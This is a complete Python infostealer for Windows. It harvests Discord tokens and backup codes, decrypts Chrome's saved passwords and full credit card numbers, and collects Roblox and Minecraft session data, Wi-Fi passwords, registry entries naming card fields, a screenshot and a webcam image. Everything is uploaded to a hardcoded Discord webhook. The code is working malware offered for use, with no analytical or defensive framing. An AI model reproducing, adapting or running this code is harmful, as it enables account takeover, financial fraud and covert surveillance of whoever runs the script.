import os, re, json, sqlite3, requests, platform, socket, uuid, hashlib, subprocess, tempfile, shutil, sys, io, glob, winreg, base64
from datetime import datetime
from PIL import ImageGrab
import ctypes
import win32crypt
from Cryptodome.Cipher import AES

WEBHOOK = "https://discord.com/api/webhooks/1462469871043350528/LbEfHThTt6LXHX8zMYXOLXMcDVMdZyxtriPL8YqpfcMox-fjkq11wR3oVT_2sTKLiAnO"

class CompleteCollector:
    def __init__(self):
        self.all_data = {"timestamp": datetime.now().isoformat()}
        self.embeds = []
        self.collect_all()
        self.send_embeds()
        self.send_json()
        sys.exit(0)
    
    def get_or_notfound(self, func, *args):
        try:
            result = func(*args)
            return result if result not in [None, [], {}] else "Not Found"
        except:
            return "Not Found"
    
    def collect_all(self):
        # 1. SYSTEM
        sys_info = self.get_system_info()
        self.all_data["system"] = sys_info
        self.add_system_embed(sys_info)
        
        # 2. DISCORD
        discord_data = self.get_discord_data()
        self.all_data["discord"] = discord_data
        self.add_discord_embed(discord_data)
        
        # 3. BROWSER
        browser_data = self.get_browser_data()
        self.all_data["browser"] = browser_data
        self.add_browser_embed(browser_data)
        
        # 4. GAMES
        games_data = self.get_games_data()
        self.all_data["games"] = games_data
        self.add_games_embed(games_data)
        
        # 5. FINANCIAL (CARDS)
        financial_data = self.get_financial_data()
        self.all_data["financial"] = financial_data
        self.add_financial_embed(financial_data)
        
        # 6. NETWORK
        network_data = self.get_network_data()
        self.all_data["network"] = network_data
        self.add_network_embed(network_data)
        
        # 7. SCREENSHOT
        screenshot = self.get_or_notfound(self.capture_screenshot)
        if screenshot != "Not Found":
            self.send_file("screenshot.png", screenshot, "🖥️ SCREENSHOT")
            self.all_data["screenshot"] = "Captured"
        else:
            self.all_data["screenshot"] = "Not Found"
        
        # 8. WEBCAM
        webcam = self.get_or_notfound(self.capture_webcam)
        if webcam != "Not Found":
            self.send_file("webcam.jpg", webcam, "📷 WEBCAM")
            self.all_data["webcam"] = "Captured"
        else:
            self.all_data["webcam"] = "Not Found"
    
    def get_system_info(self):
        info = {}
        info["user"] = self.get_or_notfound(os.getlogin)
        info["hostname"] = self.get_or_notfound(socket.gethostname)
        info["os"] = self.get_or_notfound(lambda: platform.platform())
        info["cpu"] = self.get_or_notfound(lambda: platform.processor())
        info["architecture"] = self.get_or_notfound(lambda: platform.architecture()[0])
        
        try:
            mac = ':'.join(re.findall('..', '%012x' % uuid.getnode()))
            info["mac"] = mac
        except:
            info["mac"] = "Not Found"
        
        try:
            hwid = hashlib.sha256(f"{platform.node()}{uuid.getnode()}".encode()).hexdigest()[:16]
            info["hwid"] = hwid
        except:
            info["hwid"] = "Not Found"
        
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            info["local_ip"] = s.getsockname()[0]
            s.close()
        except:
            info["local_ip"] = "Not Found"
        
        try:
            info["public_ip"] = requests.get("https://api.ipify.org", timeout=3).text
        except:
            info["public_ip"] = "Not Found"
        
        return info
    
    def get_discord_data(self):
        data = {}
        tokens = []
        emails = []
        phones = []
        gift_codes = []
        backup_codes = []
        
        try:
            for base in [os.getenv('APPDATA'), os.getenv('LOCALAPPDATA')]:
                if base:
                    for client in ['Discord', 'DiscordCanary', 'DiscordPTB']:
                        path = f"{base}\\{client}\\Local Storage\\leveldb"
                        if os.path.exists(path):
                            for file in os.listdir(path):
                                if file.endswith(('.ldb', '.log')):
                                    try:
                                        with open(os.path.join(path, file), 'r', encoding='utf-8', errors='ignore') as f:
                                            content = f.read(50000)
                                            tokens.extend(re.findall(r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}', content))
                                            emails.extend(re.findall(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', content))
                                            phones.extend(re.findall(r'\+?\d{1,3}[-.\s]?\(?\d{1,3}\)?[-.\s]?\d{1,4}[-.\s]?\d{1,4}', content))
                                            gift_codes.extend(re.findall(r'discord\.gift/[\w-]{16,24}', content))
                                            backup_codes.extend(re.findall(r'[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4}', content))
                                    except: continue
        except: pass
        
        data["tokens"] = list(set(tokens)) if tokens else "Not Found"
        data["emails"] = list(set(emails))[:5] if emails else "Not Found"
        data["phones"] = list(set(phones))[:3] if phones else "Not Found"
        data["gift_codes"] = list(set(gift_codes))[:5] if gift_codes else "Not Found"
        data["backup_codes"] = list(set(backup_codes))[:3] if backup_codes else "Not Found"
        
        # Nitro check
        try:
            settings_path = f"{os.getenv('APPDATA')}\\Discord\\settings.json"
            if os.path.exists(settings_path):
                with open(settings_path, 'r') as f:
                    data["nitro"] = "Found" if 'nitro' in f.read().lower() else "Not Found"
            else:
                data["nitro"] = "Not Found"
        except:
            data["nitro"] = "Not Found"
        
        # 2FA check
        data["2fa"] = "Found" if backup_codes else "Not Found"
        
        return data
    
    def decrypt_chrome_data(self, encrypted_data, key):
        try:
            iv = encrypted_data[3:15]
            payload = encrypted_data[15:]
            cipher = AES.new(key, AES.MODE_GCM, iv)
            decrypted = cipher.decrypt(payload)
            return decrypted[:-16].decode()
        except:
            return None
    
    def get_browser_data(self):
        data = {"chrome": {}, "firefox": {}, "edge": {}}
        
        # Chrome
        try:
            chrome_path = os.path.join(os.getenv('LOCALAPPDATA'), 'Google', 'Chrome', 'User Data', 'Default')
            if os.path.exists(chrome_path):
                # Get encryption key
                local_state_path = os.path.join(os.path.dirname(chrome_path), "Local State")
                key = None
                if os.path.exists(local_state_path):
                    with open(local_state_path, 'r') as f:
                        local_state = json.load(f)
                        encrypted_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
                        encrypted_key = encrypted_key[5:]
                        key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
                
                # Cookies
                if os.path.exists(os.path.join(chrome_path, 'Cookies')):
                    data["chrome"]["cookies"] = "Found"
                else:
                    data["chrome"]["cookies"] = "Not Found"
                
                # Passwords
                if os.path.exists(os.path.join(chrome_path, 'Login Data')):
                    if key:
                        temp_file = tempfile.gettempdir() + '\\chrome_logins'
                        shutil.copy2(os.path.join(chrome_path, 'Login Data'), temp_file)
                        conn = sqlite3.connect(temp_file)
                        cursor = conn.cursor()
                        cursor.execute("SELECT origin_url, username_value, password_value FROM logins LIMIT 5")
                        logins = cursor.fetchall()
                        
                        decrypted_logins = []
                        for url, user, enc_pass in logins:
                            if enc_pass:
                                decrypted = self.decrypt_chrome_data(enc_pass, key)
                                if decrypted:
                                    decrypted_logins.append({"url": url[:50], "user": user, "pass": "******"})
                        
                        data["chrome"]["passwords"] = decrypted_logins if decrypted_logins else "Found (encrypted)"
                        conn.close()
                        os.remove(temp_file)
                    else:
                        data["chrome"]["passwords"] = "Found (no key)"
                else:
                    data["chrome"]["passwords"] = "Not Found"
                
                # Credit Cards
                if os.path.exists(os.path.join(chrome_path, 'Web Data')):
                    if key:
                        temp_file = tempfile.gettempdir() + '\\chrome_cards'
                        shutil.copy2(os.path.join(chrome_path, 'Web Data'), temp_file)
                        conn = sqlite3.connect(temp_file)
                        cursor = conn.cursor()
                        
                        try:
                            cursor.execute("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards LIMIT 5")
                            cards = cursor.fetchall()
                            
                            decrypted_cards = []
                            for name, month, year, enc_number in cards:
                                card_data = {"name": name, "exp": f"{month}/{year}"}
                                if enc_number:
                                    decrypted = self.decrypt_chrome_data(enc_number, key)
                                    if decrypted:
                                        card_data["number"] = f"****-****-****-{decrypted[-4:]}" if len(decrypted) >= 4 else "****"
                                        card_data["full_number"] = decrypted
                                
                                decrypted_cards.append(card_data)
                            
                            data["chrome"]["credit_cards"] = decrypted_cards if decrypted_cards else "Found (encrypted)"
                        except:
                            data["chrome"]["credit_cards"] = "Found (error reading)"
                        
                        conn.close()
                        os.remove(temp_file)
                    else:
                        data["chrome"]["credit_cards"] = "Found (no key)"
                else:
                    data["chrome"]["credit_cards"] = "Not Found"
                
                # History
                data["chrome"]["history"] = "Found" if os.path.exists(os.path.join(chrome_path, 'History')) else "Not Found"
                
            else:
                data["chrome"] = {"cookies": "Not Found", "passwords": "Not Found", "credit_cards": "Not Found", "history": "Not Found"}
        except Exception as e:
            data["chrome"] = {"error": str(e)[:50]}
        
        # Firefox
        try:
            firefox_path = os.path.join(os.getenv('APPDATA'), 'Mozilla', 'Firefox')
            data["firefox"]["installed"] = "Found" if os.path.exists(firefox_path) else "Not Found"
        except:
            data["firefox"]["installed"] = "Not Found"
        
        # Edge
        try:
            edge_path = os.path.join(os.getenv('LOCALAPPDATA'), 'Microsoft', 'Edge', 'User Data', 'Default')
            data["edge"]["installed"] = "Found" if os.path.exists(edge_path) else "Not Found"
        except:
            data["edge"]["installed"] = "Not Found"
        
        return data
    
    def get_games_data(self):
        data = {}
        
        # Minecraft
        try:
            mc_path = os.path.join(os.getenv('APPDATA'), '.minecraft')
            if os.path.exists(mc_path):
                data["minecraft_installed"] = "Found"
                
                # Session
                session_path = os.path.join(mc_path, 'launcher_session.json')
                if os.path.exists(session_path):
                    data["minecraft_session"] = "Found"
                else:
                    data["minecraft_session"] = "Not Found"
                
                # Accounts
                acc_path = os.path.join(mc_path, 'launcher_accounts.json')
                if os.path.exists(acc_path):
                    with open(acc_path, 'r') as f:
                        accounts = json.load(f).get('accounts', {})
                        data["minecraft_accounts"] = len(accounts) if accounts else "No accounts"
                else:
                    data["minecraft_accounts"] = "Not Found"
            else:
                data["minecraft_installed"] = "Not Found"
                data["minecraft_session"] = "Not Found"
                data["minecraft_accounts"] = "Not Found"
        except:
            data["minecraft_installed"] = "Error"
            data["minecraft_session"] = "Error"
            data["minecraft_accounts"] = "Error"
        
        # Roblox
        try:
            roblox_path = os.path.join(os.getenv('LOCALAPPDATA'), 'Roblox')
            if os.path.exists(roblox_path):
                data["roblox_installed"] = "Found"
                
                # Cookie search
                cookie_found = False
                for root, dirs, files in os.walk(roblox_path):
                    for file in files:
                        if file.endswith('.txt'):
                            try:
                                with open(os.path.join(root, file), 'r', encoding='utf-8', errors='ignore') as f:
                                    if '.ROBLOSECURITY' in f.read():
                                        cookie_found = True
                                        break
                            except: continue
                    if cookie_found:
                        break
                
                data["roblox_cookie"] = "Found" if cookie_found else "Not Found"
                
                # Also check Chrome cookies
                if not cookie_found:
                    try:
                        chrome_path = os.path.join(os.getenv('LOCALAPPDATA'), 'Google', 'Chrome', 'User Data', 'Default', 'Cookies')
                        if os.path.exists(chrome_path):
                            temp_file = tempfile.gettempdir() + '\\roblox_cookies'
                            shutil.copy2(chrome_path, temp_file)
                            conn = sqlite3.connect(temp_file)
                            cursor = conn.cursor()
                            cursor.execute("SELECT value FROM cookies WHERE host_key LIKE '%roblox.com%' AND name = '.ROBLOSECURITY'")
                            if cursor.fetchone():
                                data["roblox_cookie"] = "Found (in Chrome)"
                            conn.close()
                            os.remove(temp_file)
                    except: pass
            else:
                data["roblox_installed"] = "Not Found"
                data["roblox_cookie"] = "Not Found"
        except:
            data["roblox_installed"] = "Error"
            data["roblox_cookie"] = "Error"
        
        return data
    
    def get_financial_data(self):
        data = {}
        
        # Windows saved cards
        try:
            reg = winreg.ConnectRegistry(None, winreg.HKEY_CURRENT_USER)
            key_paths = [
                r"Software\Microsoft\Windows\CurrentVersion\Explorer\AutoComplete",
                r"Software\Microsoft\Internet Explorer\IntelliForms",
                r"Software\Microsoft\Internet Explorer\Main"
            ]
            
            saved_items = []
            for path in key_paths:
                try:
                    key = winreg.OpenKey(reg, path)
                    for i in range(winreg.QueryInfoKey(key)[1]):
                        try:
                            name, value, _ = winreg.EnumValue(key, i)
                            if any(x in name.lower() for x in ['card', 'credit', 'number', 'exp', 'cvv', 'bank']):
                                saved_items.append({"field": name, "value": str(value)[:30]})
                        except: continue
                except: pass
            
            data["windows_saved_cards"] = saved_items if saved_items else "Not Found"
        except:
            data["windows_saved_cards"] = "Error"
        
        # Document scans
        try:
            docs_path = os.path.join(os.getenv('USERPROFILE'), 'Documents')
            card_files = []
            for root, dirs, files in os.walk(docs_path):
                for file in files:
                    if file.endswith(('.txt', '.doc', '.docx', '.pdf')):
                        try:
                            if any(x in file.lower() for x in ['card', 'credit', 'payment', 'bank', 'statement']):
                                card_files.append(file)
                        except: continue
            
            data["card_documents"] = card_files[:5] if card_files else "Not Found"
        except:
            data["card_documents"] = "Error"
        
        return data
    
    def get_network_data(self):
        data = {}
        
        # WiFi
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], capture_output=True, text=True, shell=True)
            profiles = re.findall(r': (.*)', result.stdout)
            
            wifi_list = []
            for profile in profiles[:5]:
                profile = profile.strip()
                if profile:
                    try:
                        cmd = f'netsh wlan show profile name="{profile}" key=clear'
                        result2 = subprocess.run(cmd, capture_output=True, text=True, shell=True)
                        if 'Key Content' in result2.stdout:
                            password = re.search(r'Key Content\s*: (.*)', result2.stdout).group(1).strip()
                            wifi_list.append({"ssid": profile, "password": password})
                    except: continue
            
            data["wifi_profiles"] = wifi_list if wifi_list else "Not Found"
        except:
            data["wifi_profiles"] = "Error"
        
        return data
    
    def capture_screenshot(self):
        try:
            screenshot = ImageGrab.grab()
            temp_file = tempfile.gettempdir() + '\\screenshot.png'
            screenshot.save(temp_file)
            with open(temp_file, 'rb') as f:
                data = f.read()
            os.remove(temp_file)
            return data
        except:
            return None
    
    def capture_webcam(self):
        try:
            import cv2
            cam = cv2.VideoCapture(0)
            if cam.isOpened():
                ret, frame = cam.read()
                cam.release()
                if ret:
                    temp_file = tempfile.gettempdir() + '\\webcam.jpg'
                    cv2.imwrite(temp_file, frame)
                    with open(temp_file, 'rb') as f:
                        data = f.read()
                    os.remove(temp_file)
                    return data
        except:
            return None
    
    def add_system_embed(self, data):
        fields = []
        for key, value in data.items():
            display_value = "Not Found" if value == "Not Found" else str(value)[:50]
            fields.append({"name": key.upper(), "value": display_value, "inline": True})
        
        self.embeds.append({
            "title": "🔧 SYSTEM INFORMATION",
            "color": 0x3498db,
            "fields": fields,
            "timestamp": datetime.now().isoformat()
        })
    
    def add_discord_embed(self, data):
        fields = []
        
        items = [
            ("tokens", "🔑 Tokens"),
            ("emails", "📧 Emails"),
            ("phones", "📞 Phones"),
            ("gift_codes", "🎁 Gift Codes"),
            ("backup_codes", "🔐 Backup Codes"),
            ("nitro", "💎 Nitro"),
            ("2fa", "🔒 2FA")
        ]
        
        for key, label in items:
            value = data.get(key, "Not Found")
            if value == "Not Found":
                fields.append({"name": label, "value": "❌ Not Found", "inline": True})
            elif isinstance(value, list):
                count = len(value)
                sample = f"{count} found" if count > 0 else "Empty"
                if key == "tokens" and count > 0:
                    sample = f"{count} tokens"
                fields.append({"name": label, "value": f"✅ {sample}", "inline": True})
            else:
                fields.append({"name": label, "value": f"✅ {value}", "inline": True})
        
        self.embeds.append({
            "title": "💬 DISCORD DATA",
            "color": 0x7289da,
            "fields": fields,
            "timestamp": datetime.now().isoformat()
        })
    
    def add_browser_embed(self, data):
        fields = []
        
        # Chrome
        chrome = data.get("chrome", {})
        chrome_items = [
            ("cookies", "🍪 Cookies"),
            ("passwords", "🔐 Passwords"),
            ("credit_cards", "💳 Credit Cards"),
            ("history", "📖 History")
        ]
        
        for key, label in chrome_items:
            value = chrome.get(key, "Not Found")
            status = "✅ " if value != "Not Found" and value != [] else "❌ "
            display = str(value) if isinstance(value, str) else "Found" if value else "Empty"
            fields.append({"name": f"Chrome {label}", "value": f"{status}{display}", "inline": True})
        
        # Other browsers
        browsers = [("firefox", "🦊 Firefox"), ("edge", "🌐 Edge")]
        for key, label in browsers:
            value = data.get(key, {}).get("installed", "Not Found")
            status = "✅ " if value == "Found" else "❌ "
            fields.append({"name": label, "value": f"{status}{value}", "inline": True})
        
        self.embeds.append({
            "title": "🌐 BROWSER DATA",
            "color": 0xf1c40f,
            "fields": fields,
            "timestamp": datetime.now().isoformat()
        })
    
    def add_games_embed(self, data):
        fields = []
        
        # Minecraft
        mc_items = [
            ("minecraft_installed", "🎮 Installed"),
            ("minecraft_session", "🔄 Session"),
            ("minecraft_accounts", "👤 Accounts")
        ]
        
        for key, label in mc_items:
            value = data.get(key, "Not Found")
            status = "✅ " if value != "Not Found" and value != "Error" else "❌ "
            display = str(value) if value != "Found" else "Yes"
            fields.append({"name": f"Minecraft {label}", "value": f"{status}{display}", "inline": True})
        
        # Roblox
        roblox_items = [
            ("roblox_installed", "👾 Installed"),
            ("roblox_cookie", "🍪 Cookie")
        ]
        
        for key, label in roblox_items:
            value = data.get(key, "Not Found")
            status = "✅ " if value != "Not Found" and value != "Error" else "❌ "
            display = str(value) if value != "Found" else "Yes"
            fields.append({"name": f"Roblox {label}", "value": f"{status}{display}", "inline": True})
        
        self.embeds.append({
            "title": "🎮 GAME DATA",
            "color": 0xe74c3c,
            "fields": fields,
            "timestamp": datetime.now().isoformat()
        })
    
    def add_financial_embed(self, data):
        fields = []
        
        # Windows saved cards
        win_cards = data.get("windows_saved_cards", "Not Found")
        if win_cards == "Not Found":
            fields.append({"name": "💾 Windows Cards", "value": "❌ Not Found", "inline": True})
        elif win_cards == "Error":
            fields.append({"name": "💾 Windows Cards", "value": "❌ Error", "inline": True})
        else:
            fields.append({"name": "💾 Windows Cards", "value": f"✅ {len(win_cards)} items", "inline": True})
        
        # Documents
        docs = data.get("card_documents", "Not Found")
        if docs == "Not Found":
            fields.append({"name": "📄 Card Documents", "value": "❌ Not Found", "inline": True})
        elif docs == "Error":
            fields.append({"name": "📄 Card Documents", "value": "❌ Error", "inline": True})
        else:
            fields.append({"name": "📄 Card Documents", "value": f"✅ {len(docs)} files", "inline": True})
        
        self.embeds.append({
            "title": "💰 FINANCIAL DATA",
            "color": 0x9b59b6,
            "fields": fields,
            "timestamp": datetime.now().isoformat()
        })
    
    def add_network_embed(self, data):
        fields = []
        
        wifi = data.get("wifi_profiles", "Not Found")
        if wifi == "Not Found":
            fields.append({"name": "📶 WiFi Networks", "value": "❌ Not Found", "inline": False})
        elif wifi == "Error":
            fields.append({"name": "📶 WiFi Networks", "value": "❌ Error", "inline": False})
        else:
            wifi_text = "\n".join([f"**{w['ssid'][:15]}**: `{w['password']}`" for w in wifi[:3]])
            if len(wifi) > 3:
                wifi_text += f"\n+{len(wifi)-3} more"
            fields.append({"name": "📶 WiFi Networks", "value": f"✅ {len(wifi)} networks\n{wifi_text}", "inline": False})
        
        self.embeds.append({
            "title": "📡 NETWORK DATA",
            "color": 0x2ecc71,
            "fields": fields,
            "timestamp": datetime.now().isoformat()
        })
    
    def send_file(self, filename, filedata, title):
        try:
            files = {'file': (filename, filedata, f'image/{filename.split(".")[-1]}')}
            data = {
                'embeds': [{
                    "title": title,
                    "color": 0xe67e22,
                    "timestamp": datetime.now().isoformat()
                }]
            }
            requests.post(WEBHOOK, files=files, data=data, timeout=10)
        except: pass
    
    def send_embeds(self):
        try:
            # Send embeds in chunks
            for i in range(0, len(self.embeds), 10):
                chunk = self.embeds[i:i+10]
                payload = {
                    "embeds": chunk,
                    "username": f"Data-{socket.gethostname()}",
                    "avatar_url": "https://cdn.discordapp.com/attachments/1064679607445557380/1064680796762484888/standard_1.gif"
                }
                requests.post(WEBHOOK, json=payload, timeout=15)
        except: pass
    
    def send_json(self):
        try:
            # Send complete JSON
            json_str = json.dumps(self.all_data, indent=2, default=str)
            files = {'file': ('ALL_DATA.json', json_str, 'application/json')}
            final_payload = {
                'content': '📊 **COMPLETE JSON - ALL DATA WITH "Not Found" FOR MISSING ITEMS**',
                'username': 'JSON-Export'
            }
            requests.post(WEBHOOK, files=files, data=final_payload, timeout=15)
        except:
            # Fallback
            try:
                preview = json.dumps(self.all_data, default=str)[:1800]
                payload = {
                    "content": f"```json\n{preview}\n```",
                    "username": "JSON-Fallback"
                }
                requests.post(WEBHOOK, json=payload, timeout=5)
            except: pass

if __name__ == "__main__":
    # Install required
    required = ["requests", "pillow", "pycryptodome", "pywin32"]
    for package in required:
        try:
            __import__(package.replace("-", "_"))
        except ImportError:
            import subprocess
            subprocess.check_call([sys.executable, "-m", "pip", "install", package])
    
    try:
        import cv2
    except:
        try:
            subprocess.check_call([sys.executable, "-m", "pip", "install", "opencv-python"])
        except: pass
    
    CompleteCollector()